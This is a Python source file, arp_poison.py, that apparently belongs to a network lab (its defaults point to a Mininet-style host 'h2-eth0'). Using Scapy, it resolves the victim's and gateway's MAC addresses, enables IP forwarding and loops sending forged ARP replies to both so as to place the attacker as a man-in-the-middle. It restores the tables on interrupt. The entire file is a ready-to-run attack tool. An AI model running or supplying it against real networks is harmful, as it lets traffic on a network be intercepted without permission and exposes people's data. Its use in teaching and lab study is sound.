"""
arp_poison.py - ARP Spoofing / Poisoning attack using Scapy.

Sends forged ARP Reply packets to both the victim and the gateway so that:
  - The victim believes the attacker's MAC is the gateway.
  - The gateway believes the attacker's MAC is the victim.
This positions the attacker as a Man-in-the-Middle (MITM).
"""

import argparse
import sys
import time
from datetime import datetime

from scapy.all import ARP, Ether, srp, sendp, get_if_hwaddr

import restore as _restore
import ip_forward as _ip_forward


# ---------------------------------------------------------------------------
# Helper functions
# ---------------------------------------------------------------------------

def get_mac(ip: str, interface: str) -> str:
    """Resolve the MAC address of *ip* by sending a broadcast ARP Request."""
    arp_req = ARP(pdst=ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    answered, _ = srp(broadcast / arp_req, iface=interface, timeout=2, verbose=False)
    if not answered:
        sys.exit(f"[ERROR] Could not resolve MAC for {ip}. Is the host reachable?")
    return answered[0][1].hwsrc


def build_poison_packet(target_ip: str, target_mac: str,
                        spoof_ip: str, attacker_mac: str) -> Ether:
    """
    Build a forged ARP Reply (op=2) that tells *target* that *spoof_ip*
    is at *attacker_mac* instead of its real MAC.
    """
    arp_reply = ARP(
        op=2,          # ARP Reply
        pdst=target_ip,
        hwdst=target_mac,
        psrc=spoof_ip,
        hwsrc=attacker_mac,
    )
    return Ether(dst=target_mac) / arp_reply


# ---------------------------------------------------------------------------
# Main poisoning loop
# ---------------------------------------------------------------------------

def poison(target_ip: str, gateway_ip: str, interface: str,
           interval: float, count: int) -> None:
    """
    Continuously send forged ARP Replies to the victim and the gateway.

    Args:
        target_ip:  IP of the victim host.
        gateway_ip: IP of the default gateway.
        interface:  Network interface to send packets on.
        interval:   Seconds to wait between each round of packets.
        count:      Total rounds to run (0 = infinite).
    """
    attacker_mac = get_if_hwaddr(interface)
    print(f"[*] Attacker MAC on {interface}: {attacker_mac}")

    print(f"[*] Resolving MACs for target ({target_ip}) and gateway ({gateway_ip})…")
    target_mac  = get_mac(target_ip,  interface)
    gateway_mac = get_mac(gateway_ip, interface)
    print(f"[*] Target  MAC: {target_mac}")
    print(f"[*] Gateway MAC: {gateway_mac}")

    # Build the two forged packets once; they stay the same every iteration
    pkt_to_victim  = build_poison_packet(target_ip,  target_mac,  gateway_ip, attacker_mac)
    pkt_to_gateway = build_poison_packet(gateway_ip, gateway_mac, target_ip,  attacker_mac)

    print(f"\n[*] Starting ARP Poisoning (interval={interval}s, count={'∞' if count == 0 else count})")
    print("[*] Press Ctrl+C to stop and restore ARP tables.\n")

    sent = 0
    try:
        while count == 0 or sent < count:
            sendp(pkt_to_victim,  iface=interface, verbose=False)
            sendp(pkt_to_gateway, iface=interface, verbose=False)

            ts = datetime.now().strftime("%H:%M:%S")
            print(f"[{ts}] ARP Poisoning enviado → víctima ({target_ip}) y gateway ({gateway_ip})")

            sent += 1
            time.sleep(interval)

    except KeyboardInterrupt:
        print("\n[!] Interrupted by user. Restoring ARP tables…")
        _restore.restore(target_ip, gateway_ip, interface)
        print("[✓] ARP tables restored. Exiting.")
        sys.exit(0)


# ---------------------------------------------------------------------------
# CLI entry point
# ---------------------------------------------------------------------------

def parse_args() -> argparse.Namespace:
    """Parse command-line arguments."""
    parser = argparse.ArgumentParser(
        description="ARP Spoofing attack – sends forged ARP Replies to perform MITM."
    )
    parser.add_argument("--target",    default="10.0.0.1",   help="Victim IP (default: 10.0.0.1)")
    parser.add_argument("--gateway",   default="10.0.0.254", help="Gateway IP (default: 10.0.0.254)")
    parser.add_argument("--interface", default="h2-eth0",    help="Network interface (default: h2-eth0)")
    parser.add_argument("--interval",  default=2.0, type=float, help="Seconds between sends (default: 2)")
    parser.add_argument("--count",     default=0,   type=int,   help="Packet rounds (default: 0 = infinite)")
    return parser.parse_args()


if __name__ == "__main__":
    if __import__("os").geteuid() != 0:
        sys.exit("[ERROR] This script must be run as root (sudo).")

    args = parse_args()
    _ip_forward.enable()
    poison(args.target, args.gateway, args.interface, args.interval, args.count)
